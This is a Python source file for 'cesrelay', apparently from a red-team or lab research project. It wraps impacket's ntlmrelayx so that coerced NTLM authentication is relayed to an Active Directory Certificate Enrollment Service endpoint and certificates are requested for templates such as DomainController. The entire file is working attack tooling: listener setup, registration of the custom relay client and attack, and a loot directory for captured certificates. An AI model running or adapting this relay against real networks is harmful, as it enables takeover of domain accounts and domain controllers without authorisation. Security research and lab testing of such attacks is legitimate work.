"""cesrelay: minimal ntlmrelayx front end with the CES plugin registered.

Usage:

    sudo .venv/bin/python -m cesmap.relay.cesrelay \\
        --target https://ca01.lab.local/LAB-CA01-CA_CES_UsernamePassword/service.svc/CES \\
        --template DomainController --lootdir loot --listen-port 80

The relay listener is impacket's ``HTTPRelayServer``. Trigger the victim with
the usual coercion or WebDAV path; when the victim authenticates, the relay
clients send the NTLM handshake to the CES together with the WSTEP body built
for ``--template``.

Why not ``ntlmrelayx.py -t ... --adcs``: the stock ``--adcs`` path posts the
certsrv Web Enrollment form (``/certsrv/certfnsh.asp``). The CES takes a
WS-Trust SOAP request instead, so the client and the attack are different.
``ntlmrelayx.py`` cannot import a third-party client/attack pair from the
command line, which is why this wrapper exists; the classes themselves follow
the stock HTTP client and attack interfaces so they can also be dropped into
a patched impacket tree.
"""

from __future__ import annotations

import argparse
import logging
import sys
import time

from impacket import LOG
from impacket.examples.ntlmrelayx.attacks import PROTOCOL_ATTACKS
from impacket.examples.ntlmrelayx.clients import PROTOCOL_CLIENTS
from impacket.examples.ntlmrelayx.servers import HTTPRelayServer
from impacket.examples.ntlmrelayx.utils.config import NTLMRelayxConfig
from impacket.examples.ntlmrelayx.utils.targetsutils import TargetsProcessor

from cesmap.relay.cesattack import CESAttack
from cesmap.relay.cesrelayclient import CESRelayClient, CESHTTPSRelayClient


def register_plugins() -> None:
    """Map the HTTP/HTTPS schemes to the CES client and attack."""
    PROTOCOL_CLIENTS["HTTP"] = CESRelayClient
    PROTOCOL_CLIENTS["HTTPS"] = CESHTTPSRelayClient
    PROTOCOL_ATTACKS["HTTP"] = CESAttack
    PROTOCOL_ATTACKS["HTTPS"] = CESAttack


def build_config(args) -> NTLMRelayxConfig:
    config = NTLMRelayxConfig()
    config.setProtocolClients(PROTOCOL_CLIENTS)
    config.setTargets(TargetsProcessor(singleTarget=args.target, protocolClients=PROTOCOL_CLIENTS))
    config.setAttacks({"HTTP": CESAttack, "HTTPS": CESAttack})
    config.setIsADCSAttack(True)
    config.setADCSOptions(args.template)
    config.setLootdir(args.lootdir)
    config.setListeningPort(args.listen_port)
    config.setInterfaceIp(args.interface_ip)
    config.setDisableMulti(args.once)
    config.setOutputFile(None)
    return config


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(
        prog="cesrelay",
        description="ntlmrelayx wrapper that relays NTLM to a CES WSTEP endpoint (T9)",
    )
    parser.add_argument("--target", required=True, help="CES URL, e.g. https://ca01/CA_CES_UsernamePassword/service.svc/CES")
    parser.add_argument("--template", default="Machine", help="template cn (Machine, DomainController, User)")
    parser.add_argument("--listen-port", type=int, default=80)
    parser.add_argument("--interface-ip", default="0.0.0.0")
    parser.add_argument("--lootdir", default="loot")
    parser.add_argument("--once", action="store_true", help="stop after the first relayed session")
    parser.add_argument("--debug", action="store_true")
    args = parser.parse_args(argv)

    # impacket's LOG has no handler of its own: ntlmrelayx.py configures one in
    # its main(), and a bare wrapper inherits nothing, so every line is dropped.
    # Configure stdout logging before anything is logged (lab finding, 02/12/2026).
    logging.basicConfig(
        level=logging.DEBUG if args.debug else logging.INFO,
        format="%(asctime)s %(levelname)s %(message)s",
        stream=sys.stdout,
    )

    if args.debug:
        LOG.setLevel(1)

    if "_CES_" not in args.target and not args.target.rstrip("/").upper().endswith("/CES"):
        LOG.error("target does not look like a CES endpoint (expected ..._CES_<auth>/service.svc/CES)")
        return 2
    if args.target.lower().startswith("https") and "_CES_Kerberos" in args.target:
        LOG.error("Kerberos-only CES is not NTLM-relayable; use the UsernamePassword binding")
        return 2

    register_plugins()
    config = build_config(args)
    LOG.info("relaying NTLM to %s with template %r" % (args.target, args.template))
    LOG.info("HTTP listener on %s:%d" % (args.interface_ip, args.listen_port))
    server = HTTPRelayServer(config)
    server.start()
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        LOG.info("stopping relay")
    finally:
        try:
            server.server_close()
        except Exception:
            pass
    return 0


if __name__ == "__main__":
    sys.exit(main())
